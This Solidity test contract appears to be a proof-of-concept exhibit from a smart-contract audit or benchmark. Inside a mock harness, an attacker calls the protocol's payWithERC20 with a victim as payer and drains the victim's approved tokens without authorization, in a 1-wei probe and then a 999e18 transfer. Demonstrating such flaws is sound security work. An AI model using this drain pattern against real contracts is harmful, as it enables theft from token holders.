// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_277_L02_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;

    function _setup() private {
        victim = address(0xBEEF);
        attacker = address(0xA11CE);

        mockToken.mint(victim, 1000e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        uint256 beforeBal = mockToken.balanceOf(attacker);

        // Dust probe: attacker pulls 1 wei from victim without authorization
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1, victim, attacker);

        // Incremental drain of remaining allowance
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 999e18, victim, attacker);

        uint256 afterBal = mockToken.balanceOf(attacker);
        assertGt(afterBal, beforeBal, "attacker did not drain victim tokens");
        assertEq(afterBal - beforeBal, 999e18 + 1, "unexpected drained amount");
    }
}
